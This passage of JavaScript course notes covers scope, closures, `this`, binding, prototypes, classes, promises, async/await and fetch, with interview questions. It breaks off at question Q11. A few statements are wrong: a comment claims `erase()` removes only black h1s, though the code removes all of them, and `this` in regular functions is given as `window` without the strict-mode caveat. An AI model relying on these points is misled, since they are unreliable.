# JavaScript Advanced Course — Part 3

### Complete Study Notes | Theory + Practical + Interview Q&A + Tasks

> **Prerequisites:** JavaScript Learn Everything (Part 1) + JavaScript Become Developer (Part 2)
> **Topics Covered:** Scope · Execution Context · Closures · `this` Keyword · OOP · Async JS · Fetch API · Security · Design Patterns · Performance · Testing · Production

---

## Table of Contents

### 📘 Part 1 — Core Course Content (From Transcript)

| #   | Topic                                                                                     |
| --- | ----------------------------------------------------------------------------------------- |
| 1   | [Scope & Types of Scope](#1-scope--types-of-scope)                                        |
| 2   | [Execution Context & Memory Phases](#2-execution-context--memory-phases)                  |
| 3   | [Lexical vs Dynamic Scoping](#3-lexical-vs-dynamic-scoping)                               |
| 4   | [Closures](#4-closures)                                                                   |
| 5   | [The `this` Keyword](#5-the-this-keyword)                                                 |
| 6   | [Manual Binding — `call`, `apply`, `bind`](#6-manual-binding--call-apply-bind)            |
| 7   | [Object-Oriented JavaScript](#7-object-oriented-javascript)                               |
| 8   | [Prototypes & Prototypal Inheritance](#8-prototypes--prototypal-inheritance)              |
| 9   | [Classes, Extends & Super](#9-classes-extends--super)                                     |
| 10  | [Synchronous vs Asynchronous JS](#10-synchronous-vs-asynchronous-js)                      |
| 11  | [Callbacks & Callback Hell](#11-callbacks--callback-hell)                                 |
| 12  | [Promises](#12-promises)                                                                  |
| 13  | [Async / Await](#13-async--await)                                                         |
| 14  | [Fetch API & HTTP Basics](#14-fetch-api--http-basics)                                     |
| 15  | [Interview Questions & Answers (Beginner–Intermediate)](#15-interview-questions--answers) |
| 16  | [Practice Tasks (Beginner–Intermediate)](#16-practice-tasks)                              |

---

### 🔬 Part 2 — Senior Software Engineer Extensions

| #   | Topic                                                                                            |
| --- | ------------------------------------------------------------------------------------------------ |
| 17  | [JavaScript Engine Internals — V8 Deep Dive](#17-javascript-engine-internals--v8-deep-dive)      |
| 18  | [Advanced Asynchronous Patterns](#18-advanced-asynchronous-patterns)                             |
| 19  | [Memory Leaks — Detection & Prevention](#19-memory-leaks--detection--prevention)                 |
| 21  | [Advanced Design Patterns](#21-advanced-design-patterns)                                         |
| 22  | [Performance Optimization Techniques](#22-performance-optimization-techniques)                   |
| 23  | [Advanced Error Handling](#23-advanced-error-handling)                                           |
| 24  | [Modern JavaScript Features (ES2020–ES2024)](#24-modern-javascript-features-es2020es2024)        |
| 26  | [Testing JavaScript Code](#26-testing-javascript-code)                                           |
| 27  | [Web APIs Every Senior Dev Must Know](#27-web-apis-every-senior-dev-must-know)                   |
| 28  | [TypeScript for Senior Engineers](#28-typescript-for-senior-engineers)                           |
| 29  | [Additional Interview Questions (Senior Level)](#29-additional-interview-questions-senior-level) |
| 30  | [Extended Practice Tasks (Senior Level)](#30-extended-practice-tasks-senior-level)               |

---

### 🔐 Part 3 — Senior Cybersecurity Expert Extensions

| #   | Topic                                                                                                                                     |
| --- | ----------------------------------------------------------------------------------------------------------------------------------------- |
| 20  | [Security — JavaScript Vulnerabilities (Cybersecurity Expert Level)](#20-security--javascript-vulnerabilities-cybersecurity-expert-level) |
| 25  | [Security Hardening Checklist](#25-security-hardening-checklist)                                                                          |
| 34  | [Advanced Security — Penetration Testing Concepts](#34-advanced-security--penetration-testing-concepts)                                   |
| 35  | [Network Security & Fetch Hardening](#35-network-security--fetch-hardening)                                                               |

---

### 🏗️ Part 4 — System Design & Architecture

| #   | Topic                                                                                             |
| --- | ------------------------------------------------------------------------------------------------- |
| 31  | [JavaScript Runtime Architecture — Deep Dive](#31-javascript-runtime-architecture--deep-dive)     |
| 32  | [Advanced Closure Patterns](#32-advanced-closure-patterns)                                        |
| 33  | [Advanced OOP — SOLID Principles in JavaScript](#33-advanced-oop--solid-principles-in-javascript) |
| 36  | [State Management Patterns](#36-state-management-patterns)                                        |
| 37  | [Browser Storage — Complete Guide](#37-browser-storage--complete-guide)                           |
| 38  | [WebSocket & Real-Time Communication](#38-websocket--real-time-communication)                     |
| 39  | [Advanced Testing Patterns](#39-advanced-testing-patterns)                                        |
| 40  | [Deployment & Production Best Practices](#40-deployment--production-best-practices)               |
| 41  | [Final Senior-Level Interview Questions](#41-final-senior-level-interview-questions)              |
| 42  | [Complete Senior Engineer Checklist](#42-complete-senior-engineer-checklist)                      |

---

### 📊 Quick Stats

| Metric         | Count  |
| -------------- | ------ |
| Total Sections | 42     |
| Interview Q&As | 35     |
| Code Examples  | 100+   |
| Practice Tasks | 15     |
| Total Lines    | 4,400+ |

---

## 1. Scope & Types of Scope

### What is Scope?

**Scope** defines the boundary within which a variable or function is accessible. In simple terms — _where can you use a variable you created?_

### Three Types of Scope

| Scope Type         | Where it applies                                  | Keywords                                   |
| ------------------ | ------------------------------------------------- | ------------------------------------------ |
| **Global Scope**   | Entire codebase — accessible anywhere             | `var`, `let`, `const` (outside all blocks) |
| **Function Scope** | Only inside the function it was created in        | `var` inside a function                    |
| **Block Scope**    | Only inside the `{}` block (if, while, for, etc.) | `let`, `const`                             |

### Global Scope

```js
var a = 10 // Global — accessible anywhere in the file
console.log(a) // ✅ 10

function greet() {
  console.log(a) // ✅ still accessible
}
```

### Function Scope

```js
function myFunc() {
  var a = 12 // Function scoped
  console.log(a) // ✅ 12
}

console.log(a) // ❌ ReferenceError: a is not defined
```

> `var` is **function-scoped** — it only lives inside its parent function. You cannot access it outside.

### Block Scope

```js
if (true) {
  let x = 5 // Block scoped
  const y = 10 // Block scoped
  var z = 15 // Function/Global scoped (NOT block scoped!)
}

console.log(z) // ✅ 15 (var ignores block scope)
console.log(x) // ❌ ReferenceError
```

> **Key Rule:** `let` and `const` are **block-scoped**. `var` is **function-scoped** (it ignores block boundaries like `if`, `for`, etc.)

### Scope Chain

When JS can't find a variable locally, it looks up to the parent scope, then grandparent scope, and so on — this is called the **Scope Chain**.

```js
var globalVar = 'I am global'

function outer() {
  var outerVar = 'I am outer'

  function inner() {
    console.log(globalVar) // ✅ found via scope chain
    console.log(outerVar) // ✅ found in parent scope
  }

  inner()
}
```

---

## 2. Execution Context & Memory Phases

### What is Execution Context?

An **Execution Context** is an abstract concept — like an invisible box/container that JavaScript creates every time a function is about to run.

> Think of it like a stage that gets set up before any actor performs.

It is **hypothetical** (you can't see it), but JavaScript internally uses it to manage code execution.

### Two Phases of Execution Context

Every Execution Context runs in **two phases**:

#### Phase 1 — Memory Creation Phase (Hoisting Phase)

- JavaScript scans the function before running it.
- It allocates memory for all variables and functions.
- Variables are set to `undefined` initially.
- Function declarations are stored fully.

#### Phase 2 — Execution Phase

- JavaScript runs the code line by line.
- Variables get their actual values assigned.
- Functions get invoked.

### Diagram

```
┌──────────────────────────────────┐
│        EXECUTION CONTEXT         │
│                                  │
│  Phase 1: Memory Creation        │
│  ─────────────────────────────   │
│  var a → undefined               │
│  var b → undefined               │
│  function foo → full definition  │
│                                  │
│  Phase 2: Execution              │
│  ─────────────────────────────   │
│  a = 10   (actual value)         │
│  b = 20   (actual value)         │
│  foo()    (function runs)        │
└──────────────────────────────────┘
```

### Practical Example

```js
console.log(a) // undefined (memory allocated but not assigned yet)
var a = 10
console.log(a) // 10

greet() // ✅ Works! — function hoisted fully

function greet() {
  console.log('Hello!')
}
```

### Call Stack

JavaScript manages multiple Execution Contexts using a **Call Stack** (LIFO — Last In, First Out).

```
Global EC → function A EC → function B EC
                           ← B finishes, popped
              ← A finishes, popped
← Global finishes
```

---

## 3. Lexical vs Dynamic Scoping

### Lexical Scoping (JavaScript uses this)

**Lexical** means **physical location** of code. Where you _write_ the variable determines what it can access — not where it is _called from_.

```js
var a = 12 // written in global scope

function abcd() {
  console.log(a) // looks at where abcd is written — global scope
}

function dfg() {
  var a = 13 // local to dfg
  abcd() // calling abcd from inside dfg
}

dfg() // prints 12, NOT 13
```

> `abcd` is physically written in global scope. So `a` resolves to the global `a = 12`, regardless of where `abcd` is called from.

### Dynamic Scoping (NOT in JavaScript)

In dynamic scoping, the value of a variable depends on **where the function is called from** (not where it's written). JavaScript does NOT follow this.

### Summary

|                  | Lexical Scoping                   | Dynamic Scoping              |
| ---------------- | --------------------------------- | ---------------------------- |
| **Based on**     | Where code is _written_           | Where code is _called_       |
| **Used in**      | JavaScript, most modern languages | Some older/special languages |
| **Predictable?** | ✅ Yes                            | ❌ Less predictable          |

---

## 4. Closures

### Definition

A **closure** is a function that:

1. Is **inside** a parent function
2. Is **returned** from that parent function
3. **Uses** a variable from the parent function

```js
function parentFunc() {
  var a = 12 // parent variable

  return function () {
    // returned inner function
    console.log(a) // uses parent's variable → CLOSURE
  }
}

const fn = parentFunc()
fn() // prints 12 — even though parentFunc() has finished!
```

### Why is this a Big Deal?

Normally, when a function finishes executing, its variables are **destroyed** from memory. But with closures, the inner function _keeps a reference_ (a backlink) to the parent's variables even after the parent has finished running.

JavaScript stores this backlink in a special property called `[[Environment]]`.

### How Variables are Preserved

```
parentFunc() runs → creates variable a = 12
                  → returns inner function
parentFunc() ends → a should be destroyed...
                  BUT → closure was created
                  → JS stores backlink [[Environment]] → { a: 12 }
                  → inner function retains access to a
```

### Use Case 1 — Private Counter

```js
function countForMe() {
  let c = 0 // private variable

  return function () {
    c++
    console.log(c)
  }
}

const counter1 = countForMe()
counter1() // 1
counter1() // 2
counter1() // 3

const counter2 = countForMe() // NEW independent counter
counter2() // 1 (its own separate c)
counter2() // 2
```

> Each call to `countForMe()` creates a **new, independent closure** with its own `c`.

### Use Case 2 — Encapsulation

**Encapsulation** = hiding inner logic and only exposing what's needed.

```js
function clickLimiter() {
  let clicks = 0 // private — cannot be changed from outside

  return function () {
    if (clicks < 5) {
      clicks++
      console.log(`Clicked ${clicks} times`)
    } else {
      console.log('Limit exceeded! Try after some time.')
    }
  }
}

const limitedClick = clickLimiter()
limitedClick() // Clicked 1 times
limitedClick() // Clicked 2 times
// ...after 5 clicks:
limitedClick() // Limit exceeded!

// Someone tries to cheat:
clicks = 0 // ❌ This creates a NEW global variable — doesn't affect the closure!
```

### Closure Toast Notification (Practical Project)

```js
function createToaster(config) {
  // config = { positionX: 'right', positionY: 'top', theme: 'dark', duration: 3 }

  return function (notification) {
    const div = document.createElement('div')
    div.textContent = notification
    div.className = `fixed p-4 rounded shadow text-white
                     ${config.theme === 'dark' ? 'bg-gray-800' : 'bg-gray-100 text-black'}
                     ${config.positionX === 'right' ? 'right-5' : 'left-5'}
                     ${config.positionY === 'bottom' ? 'bottom-5' : 'top-5'}`

    document.body.appendChild(div)

    setTimeout(() => {
      document.body.removeChild(div)
    }, config.duration * 1000)
  }
}

// Create a toaster with default config
const toaster = createToaster({
  positionX: 'right',
  positionY: 'top',
  theme: 'dark',
  duration: 3,
})

// Use it anywhere
toaster('Download Done!')
toaster('Mohammad Abdul accepted your request')
```

---

## 5. The `this` Keyword

### What is `this`?

`this` is a **special keyword** in JavaScript whose value **changes depending on where and how it is used**. It does not have one fixed value.

### `this` Value in Different Contexts

| Context                               | Value of `this`                      |
| ------------------------------------- | ------------------------------------ |
| Global scope                          | `window` object                      |
| Regular function                      | `window` object                      |
| Method (ES5 function in object)       | The object itself                    |
| Method (ES6 arrow function in object) | `window` (inherits from parent)      |
| ES5 function inside ES5 method        | `window`                             |
| Arrow function inside ES5 method      | The object (inherits from method)    |
| Event handler                         | The element the event is attached to |
| Class constructor (with `new`)        | The new blank object                 |

### Global Scope

```js
console.log(this) // Window object
```

### Inside a Regular Function

```js
function abcd() {
  console.log(this) // Window object
}
abcd()
```

### Inside a Method (Object Function)

```js
const obj = {
  name: 'Mohammad Abdul',
  sayName: function () {
    // ES5 function — this = obj
    console.log(this) // { name: 'Mohammad Abdul', sayName: f }
    console.log(this.name) // "Mohammad Abdul"
  },
}

obj.sayName()
```

> ⚠️ If you use an **arrow function** as a method, `this` becomes `window` — avoid this!

```js
const obj = {
  name: 'Mohammad Abdul',
  sayName: () => {
    // ❌ Arrow function — this = window
    console.log(this) // Window object
  },
}
```

### Arrow Function Inside ES5 Method

Arrow functions inherit `this` from their **parent scope**.

```js
const obj = {
  name: 'Mohammad Abdul',
  sayName: function () {
    // this = obj
    const inner = () => {
      console.log(this.name) // ✅ "Mohammad Abdul" — arrow inherits from sayName
    }
    inner()
  },
}

obj.sayName() // "Mohammad Abdul"
```

### ES5 Function Inside ES5 Method

```js
const obj = {
  name: 'Mohammad Abdul',
  sayName: function () {
    // this = obj
    function inner() {
      console.log(this) // ❌ Window — regular function resets this
    }
    inner()
  },
}
```

### Inside Event Handler

```js
document.querySelector('h1').addEventListener('click', function () {
  console.log(this) // <h1> element — the element the listener is on
  this.style.color = 'red' // ✅ works!
})
```

### Inside a Class

```js
class Animal {
  constructor(name) {
    this.name = name // this = blank object created by new
  }
}

const dog = new Animal('Dog')
console.log(dog.name) // "Dog"
```

---

## 6. Manual Binding — `call`, `apply`, `bind`

### Why Manual Binding?

Sometimes a function has `this = window`, but you want `this` to point to your own object. You can **manually set** `this` using `call`, `apply`, or `bind`.

### `call()`

Calls the function **immediately** and sets `this` to whatever you pass.

```js
const obj = { name: 'Mohammad Abdul', age: 26 }

function abcd(a, b, c) {
  console.log(this.name) // uses obj as this
  console.log(a, b, c)
}

abcd.call(obj, 1, 2, 3)
// Output: "Mohammad Abdul"  1 2 3
```

### `apply()`

Same as `call`, but extra arguments are passed as an **array**.

```js
abcd.apply(obj, [1, 2, 3])
// Output: "Mohammad Abdul"  1 2 3
```

|           | `call`          | `apply`     |
| --------- | --------------- | ----------- |
| Execution | Immediate       | Immediate   |
| Arguments | Comma-separated | As an array |

### `bind()`

Does **NOT** call the function immediately. Returns a **new copy** of the function with `this` permanently set.

```js
const boundFn = abcd.bind(obj, 1, 2, 3)
// abcd is NOT called yet

boundFn() // NOW it runs
// Output: "Mohammad Abdul"  1 2 3
```

### Real-World `bind` Use Case

```js
const userManager = {
  users: [],

  init: function () {
    const form = document.querySelector('form')
    form.addEventListener('submit', this.submitForm.bind(this))
    //                                           ^^^^^^^^^^^
    // Without bind, this inside submitForm = form element
    // With bind, this = userManager object
  },

  submitForm: function (e) {
    e.preventDefault()
    console.log(this.users) // ✅ accesses userManager.users correctly
  },
}

userManager.init()
```

---

## 7. Object-Oriented JavaScript

### Why OOP?

Imagine a game with 100 enemies. Each enemy has `health`, `attack`, `name`, `speed`. Without OOP:

```js
// ❌ BAD — not scalable
const enemy1 = { health: 100, attack: 20, name: 'Goblin' }
const enemy2 = { health: 80, attack: 15, name: 'Orc' }
// ... 98 more enemies manually
```

With OOP, you create a **blueprint (factory)** and generate as many objects as you need.

### Constructor Functions

A **constructor function** is a regular function that:

- Has its first letter **capitalized** (convention)
- Is called with the **`new`** keyword
- Uses **`this`** to attach properties to the new object

```js
function CreatePencil(name, price, color, company) {
  this.name = name
  this.price = price
  this.color = color
  this.company = company
}

const pencil1 = new CreatePencil('Natraj', 10, 'black', 'Natraj Co.')
const pencil2 = new CreatePencil('Doms', 10, 'white', 'Doms Co.')

console.log(pencil1) // { name: 'Natraj', price: 10, color: 'black', company: 'Natraj Co.' }
console.log(pencil2) // { name: 'Doms', price: 10, color: 'white', company: 'Doms Co.' }
```

### What `new` Does Step by Step

```
1. Creates a blank empty object {}
2. Sets this = that blank object
3. Runs the constructor function
4. All this.property = value fills the blank object
5. Returns the filled object automatically
```

### Adding Methods Inside Constructor

```js
function CreatePencil(name, price, color) {
  this.name = name
  this.price = price
  this.color = color

  this.write = function (text) {
    const h1 = document.createElement('h1')
    h1.textContent = text
    h1.style.color = this.color
    document.body.appendChild(h1)
  }
}

const p1 = new CreatePencil('Natraj', 10, 'black')
const p2 = new CreatePencil('Apsara', 12, 'blue')

p1.write('Hello World') // black text
p2.write('Good Morning') // blue text
```

---

## 8. Prototypes & Prototypal Inheritance

### The Problem with Methods in Constructor

Every `new` instance gets its **own copy** of methods — this wastes memory.

```js
const p1 = new CreatePencil('Natraj', 10, 'black')
const p2 = new CreatePencil('Apsara', 12, 'blue')

// p1.write and p2.write are TWO separate function copies in memory!
```

### Solution — Prototype

The **prototype** is a **shared memory space** attached to every constructor function. Properties/methods added to the prototype are **shared** across all instances — not duplicated.

```js
function CreatePencil(name, price, color) {
  this.name = name
  this.price = price
  this.color = color
  // ✅ No write method here
}

// Add write to prototype — shared by ALL instances
CreatePencil.prototype.write = function (text) {
  const h1 = document.createElement('h1')
  h1.textContent = text
  h1.style.color = this.color
  document.body.appendChild(h1)
}

const p1 = new CreatePencil('Natraj', 10, 'black')
const p2 = new CreatePencil('Apsara', 12, 'blue')

// p1 and p2 both share ONE write function from prototype
p1.write('Hello!') // black
p2.write('Hi!') // blue
```

### Shared Properties via Prototype

```js
CreatePencil.prototype.company = 'Sheryians'
// All pencils share this — no duplication in memory

console.log(p1.company) // "Sheryians"
console.log(p2.company) // "Sheryians"
```

### Prototypal vs Classical Inheritance

|             | Classical Inheritance       | Prototypal Inheritance           |
| ----------- | --------------------------- | -------------------------------- |
| **How**     | Class extends Class         | Object inherits from Object      |
| **Used in** | Java, C++, JS (via `class`) | JavaScript (original/native way) |
| **Syntax**  | `class B extends A`         | `Object.create(a)`               |

```js
// Prototypal Inheritance Example
const coffee = {
  color: 'dark',
  drink() {
    console.log('Drinking coffee')
  },
}

const arabicaCoffee = Object.create(coffee) // inherits from coffee
arabicaCoffee.taste = 'bitter'

arabicaCoffee.drink() // ✅ inherited from coffee prototype
```

---

## 9. Classes, Extends & Super

### Classes — Syntactic Sugar

ES6 `class` is just a cleaner way to write constructor functions + prototype methods. Internally it works the same.

```js
class CreatePencil {
  constructor(name, price, color) {
    this.name = name
    this.price = price
    this.color = color
  }

  write(text) {
    const h1 = document.createElement('h1')
    h1.textContent = text
    h1.style.color = this.color
    document.body.appendChild(h1)
  }

  erase() {
    document.querySelectorAll('h1').forEach((el) => el.remove())
  }
}

const p1 = new CreatePencil('Natraj', 10, 'black')
const p2 = new CreatePencil('Apsara', 12, 'blue')

p1.write('Hello!')
p2.write('Hi there!')
p1.erase() // removes only black-colored h1s
```

### Inheritance with `extends` and `super`

`extends` lets a child class inherit everything from a parent class.
`super()` calls the parent class's constructor.

```js
class User {
  constructor(name, address, username, email, role) {
    this.name = name
    this.address = address
    this.username = username
    this.email = email
    this.role = role
  }

  write(text) {
    const h1 = document.createElement('h1')
    h1.textContent = `${this.name}: ${text}`
    document.body.appendChild(h1)
  }

  checkRole() {
    return `You are a ${this.role}`
  }
}

class Admin extends User {
  constructor(name, address, username, email) {
    super(name, address, username, email, 'admin') // calls User's constructor
    // Admin-specific role is hardcoded
  }

  removeAll() {
    document.querySelectorAll('h1').forEach((el) => el.remove())
  }
}

const u1 = new User('Mohammad Abdul', 'Bhopal', 'Mohammad Abdul123', 'h@x.com', 'user')
const u2 = new User('Mohammad Abdulita', 'Delhi', 'Mohammad Abduli', 'hi@x.com', 'user')
const a1 = new Admin('Admin', 'Secret', 'admin1', 'admin@x.com')

u1.write('Hello!') // "Mohammad Abdul: Hello!"
u2.write('Good morning!') // "Mohammad Abdulita: Good morning!"
a1.write('Admin message') // "Admin: Admin message"
a1.removeAll() // removes all h1s

console.log(u1.checkRole()) // "You are a user"
console.log(a1.checkRole()) // "You are a admin"
```

---

## 10. Synchronous vs Asynchronous JS

### Synchronous Code

Code that runs **line by line**, one after another, waiting for each operation to finish before moving to the next.

```js
console.log('1')
console.log('2')
console.log('3')
// Output: 1, 2, 3 — always in order
```

### Asynchronous Code

Code that **doesn't block** the next line. Some operations take time (API calls, timers, file reads). Instead of waiting, JS moves on and comes back when the result is ready.

```js
console.log('1')

setTimeout(() => {
  console.log('2') // runs after 2 seconds
}, 2000)

console.log('3')
// Output: 1, 3, 2
```

### Why Async?

| Operation                    | Why it's async     |
| ---------------------------- | ------------------ |
| API calls                    | Network takes time |
| `setTimeout` / `setInterval` | Timer-based        |
| File read/write              | Disk I/O is slow   |
| Database queries             | Network/disk       |

### JavaScript Event Loop (Concept)

```
Call Stack → runs sync code
    ↓
Web APIs → handles async tasks (setTimeout, fetch, etc.)
    ↓
Callback Queue → stores completed async callbacks
    ↓
Event Loop → moves callbacks to Call Stack when it's empty
```

---

## 11. Callbacks & Callback Hell

### What is a Callback?

A **callback** is a function passed as an argument to another function. The receiving function calls it at the right time.

```js
function fetchUser(username, callback) {
  setTimeout(() => {
    const user = { username, age: 26, email: 'Mohammad Abdul@x.com' }
    callback(user) // calling the callback when data is ready
  }, 2000)
}

fetchUser('Mohammad Abdul', function (data) {
  console.log(data) // called after 2 seconds
})
```

### Callback Hell (Pyramid of Doom)

When you need multiple sequential async operations, callbacks nest deeply — making code unreadable and hard to maintain.

```js
fetchProfile('Mohammad Abdul', function (data) {
  // Got profile

  fetchAllPosts(data._id, function (posts) {
    // Got all posts

    fetchSavedPosts(data._id, function (savedPosts) {
      // Got saved posts

      fetchComments(savedPosts[0]._id, function (comments) {
        // Got comments
        // ... keeps going deeper
      })
    })
  })
})
```

This Christmas-tree / pyramid pattern is called **Callback Hell**. It is:

- Hard to read
- Hard to debug
- Hard to maintain

**Solution:** Promises and Async/Await.

---

## 12. Promises

### What is a Promise?

A **Promise** is an object representing the eventual completion or failure of an asynchronous operation. It has **3 states**:

| State         | Meaning                                     |
| ------------- | ------------------------------------------- |
| **Pending**   | Operation is still in progress              |
| **Fulfilled** | Operation completed successfully (resolved) |
| **Rejected**  | Operation failed                            |

### Creating a Promise

```js
const pr = new Promise((resolve, reject) => {
  setTimeout(() => {
    const randomNum = Math.floor(Math.random() * 10)

    if (randomNum > 5) {
      resolve(randomNum) // success
    } else {
      reject(randomNum) // failure
    }
  }, 3000)
})
```

### Consuming a Promise

```js
pr.then((value) => {
  console.log('Resolved with:', value) // runs on resolve
}).catch((err) => {
  console.log('Rejected with:', err) // runs on reject
})
```

### Promise Chaining — Replacing Callback Hell

```js
function fetchProfile(username) {
  return new Promise((resolve, reject) => {
    setTimeout(() => {
      resolve({ username, _id: 'abc123', email: 'h@x.com' })
    }, 2000)
  })
}

function fetchAllPosts(userId) {
  return new Promise((resolve, reject) => {
    setTimeout(() => {
      resolve(['Post 1', 'Post 2', 'Post 3'])
    }, 2000)
  })
}

// Clean chaining — no nesting!
fetchProfile('Mohammad Abdul')
  .then((data) => {
    console.log('Profile:', data)
    return fetchAllPosts(data._id) // return next promise
  })
  .then((posts) => {
    console.log('Posts:', posts)
  })
  .catch((err) => {
    console.log('Error:', err) // single catch for ALL errors
  })
```

---

## 13. Async / Await

### What is Async/Await?

`async/await` is **syntactic sugar** over Promises. It makes asynchronous code look and read like synchronous code — cleaner and more readable.

### Rules

- Any function with `async` keyword can use `await` inside it.
- `await` pauses execution of the async function until the Promise resolves or rejects.
- Always wrap `await` in a `try/catch` block.

### Syntax

```js
async function myFunction() {
  try {
    const result = await somePromise
    console.log(result) // runs after promise resolves
  } catch (err) {
    console.log(err) // runs if promise rejects
  }
}

myFunction() // must call the async function!
```

### Rewriting Promise Chain with Async/Await

```js
async function loadData() {
  try {
    const profile = await fetchProfile('Mohammad Abdul')
    console.log('Profile:', profile)

    const posts = await fetchAllPosts(profile._id)
    console.log('Posts:', posts)

    const savedPosts = await fetchSavedPosts(profile._id)
    console.log('Saved Posts:', savedPosts)
  } catch (err) {
    console.log('Something went wrong:', err)
  }
}

loadData()
```

### Comparison

```js
// ❌ Callback Hell
fetchA(function (a) {
  fetchB(a, function (b) {
    fetchC(b, function (c) {
      /* ... */
    })
  })
})

// 🟡 Promise Chain
fetchA()
  .then((a) => fetchB(a))
  .then((b) => fetchC(b))
  .catch((err) => console.log(err))

// ✅ Async/Await (cleanest)
async function run() {
  try {
    const a = await fetchA()
    const b = await fetchB(a)
    const c = await fetchC(b)
  } catch (err) {
    console.log(err)
  }
}
```

---

## 14. Fetch API & HTTP Basics

### What is an API?

An **API (Application Programming Interface)** in web development is a **URL** that, when visited, returns data (usually in JSON format).

Example: `https://randomuser.me/api/?results=3`

### JSON Format

**JSON (JavaScript Object Notation)** is the standard format for exchanging data between frontend and backend.

```json
{
  "name": "Mohammad Abdul",
  "age": 26,
  "email": "Mohammad Abdul@example.com"
}
```

### Fetch API

`fetch()` is a built-in JavaScript function to make HTTP requests.

```js
fetch('https://randomuser.me/api/?results=3')
  .then((rawData) => rawData.json()) // Step 1: Convert stream to JSON
  .then((data) => {
    console.log(data.results) // Step 2: Use the actual data
  })
  .catch((err) => {
    console.log('Error:', err)
  })
```

> ⚠️ **Important:** `fetch` returns a **readable stream**, not direct data. You must call `.json()` on the raw response first to convert it.

### Using Fetch with Async/Await

```js
async function getUsers() {
  try {
    const rawData = await fetch('https://randomuser.me/api/?results=5')
    const data = await rawData.json() // convert to readable JSON
    console.log(data.results)
  } catch (err) {
    console.log('Fetch failed:', err)
  }
}

getUsers()
```

### HTTP Methods

| Method   | Purpose                      |
| -------- | ---------------------------- |
| `GET`    | Retrieve data from server    |
| `POST`   | Send data to server (create) |
| `PUT`    | Update existing data         |
| `DELETE` | Delete data                  |
| `PATCH`  | Partially update data        |

### Sending a POST Request (Form Submission)

```js
const form = document.querySelector('form')

form.addEventListener('submit', async (e) => {
  e.preventDefault()

  const name = document.querySelector('#name').value
  const email = document.querySelector('#email').value
  const password = document.querySelector('#password').value

  try {
    const response = await fetch('https://your-api.com/register', {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({ name, email, password }), // must stringify!
    })

    const data = await response.json()
    console.log('Registered:', data)
  } catch (err) {
    console.log('Error:', err)
  }
})
```

### HTTP Status Codes (Quick Reference)

| Range   | Category        | Example                        |
| ------- | --------------- | ------------------------------ |
| 200–299 | ✅ Success      | 200 OK, 201 Created            |
| 300–399 | 🔄 Redirection  | 301 Moved Permanently          |
| 400–499 | ❌ Client Error | 400 Bad Request, 404 Not Found |
| 500–599 | 🔥 Server Error | 500 Internal Server Error      |

### Real-World User Cards Project

```js
// Full project: fetch users and display as cards

async function getUsers() {
  const usersContainer = document.querySelector('.users')
  usersContainer.innerHTML = '' // clear old cards

  try {
    const raw = await fetch('https://randomuser.me/api/?results=3')
    const data = await raw.json()

    data.results.forEach((user) => {
      const card = document.createElement('div')
      card.className = 'card bg-gray-800 text-white p-4 rounded-lg'

      const img = document.createElement('img')
      img.src = user.picture.large
      img.className = 'w-20 h-20 rounded-full'

      const name = document.createElement('h2')
      name.textContent = `${user.name.first} ${user.name.last}`

      const email = document.createElement('p')
      email.textContent = user.email

      card.appendChild(img)
      card.appendChild(name)
      card.appendChild(email)
      usersContainer.appendChild(card)
    })
  } catch (err) {
    console.log('Error loading users:', err)
  }
}

// Refresh button
document.querySelector('#refresh').addEventListener('click', getUsers)

getUsers() // initial load
```

---

## 15. Interview Questions & Answers

### 🔹 Scope

**Q1. What is the difference between `var`, `let`, and `const` in terms of scope?**

> `var` is **function-scoped** — it is accessible anywhere within the function it is declared in, ignoring blocks like `if`, `for`, etc. `let` and `const` are **block-scoped** — they are only accessible within the `{}` block they are declared in. Additionally, `var` is hoisted with `undefined`, while `let` and `const` are hoisted but not initialized (temporal dead zone).

**Q2. What is the Scope Chain?**

> When JavaScript cannot find a variable in the current scope, it looks up to the parent scope, then the grandparent scope, and so on until it reaches the global scope. This lookup chain is called the **Scope Chain**. If the variable is not found at the global level, a `ReferenceError` is thrown.

---

### 🔹 Execution Context

**Q3. What is an Execution Context? How many types are there?**

> An **Execution Context** is an abstract environment where JavaScript code is evaluated and executed. There are three types:
>
> 1. **Global Execution Context (GEC)** — created when the script first runs
> 2. **Function Execution Context (FEC)** — created every time a function is called
> 3. **Eval Execution Context** — created inside `eval()` (rarely used)
>
> Each context has two phases: **Memory Creation Phase** (variables set to `undefined`, functions fully hoisted) and **Execution Phase** (code runs line by line).

**Q4. What is hoisting?**

> Hoisting is JavaScript's behavior of moving variable and function declarations to the top of their scope during the Memory Creation Phase of the Execution Context. `var` declarations are hoisted with value `undefined`. Function declarations are hoisted completely. `let` and `const` are hoisted but not initialized — accessing them before declaration throws a `ReferenceError` (Temporal Dead Zone).

---

### 🔹 Closures

**Q5. What is a closure? Give a practical example.**

> A **closure** is a function that has access to variables from its parent function's scope even after the parent function has finished executing. JavaScript achieves this by storing a `[[Environment]]` reference (backlink) to the outer scope variables.
>
> ```js
> function counter() {
>   let count = 0
>   return () => ++count
> }
> const c = counter()
> c() // 1
> c() // 2
> ```

**Q6. What is the difference between a closure and a regular function?**

> A regular function only has access to its own scope and the global scope. A closure, in addition, retains access to its parent function's scope even after the parent function has returned. Closures are used for data privacy, factory functions, memoization, and event handlers with preserved state.

**Q7. What is encapsulation in JavaScript?**

> Encapsulation is the practice of hiding internal logic and only exposing what is necessary. In JavaScript, closures achieve encapsulation by making certain variables **private** (inaccessible from outside the function). Only the returned functions can access and modify those private variables.

---

### 🔹 `this` Keyword

**Q8. What is the value of `this` in different scenarios?**

> - **Global scope / regular function:** `window` (in browsers)
> - **Object method (ES5 function):** The object itself
> - **Arrow function as method:** `window` (inherits from parent — object literal is in global scope)
> - **Arrow function inside ES5 method:** The object (inherits from method's `this`)
> - **Event listener:** The element the listener is attached to
> - **Class with `new`:** The newly created blank object

**Q9. Why should you NOT use arrow functions as object methods?**

> Arrow functions do not have their own `this`. They inherit `this` lexically from their parent scope. When used as object methods, the parent scope is where the object literal is written — usually global scope — so `this` becomes `window` instead of the object. This breaks expected behavior.

---

### 🔹 call, apply, bind

**Q10. What is the difference between `call`, `apply`, and `bind`?**

> All three manually set the `this` value for a function:
>
> - **`call(obj, arg1, arg2)`** — calls the function immediately, passes args comma-separated
> - **`apply(obj, [arg1, arg2])`** — calls the function immediately, passes args as an array
> - **`bind(obj, arg1, arg2)`** — does NOT call immediately; returns a **new function** with `this` permanently bound
>
> Use `bind` when you want to save the function for later use (e.g., event listeners, setTimeout).

---

### 🔹 OOP

**Q11. What is the difference between a constructor function and a class?**

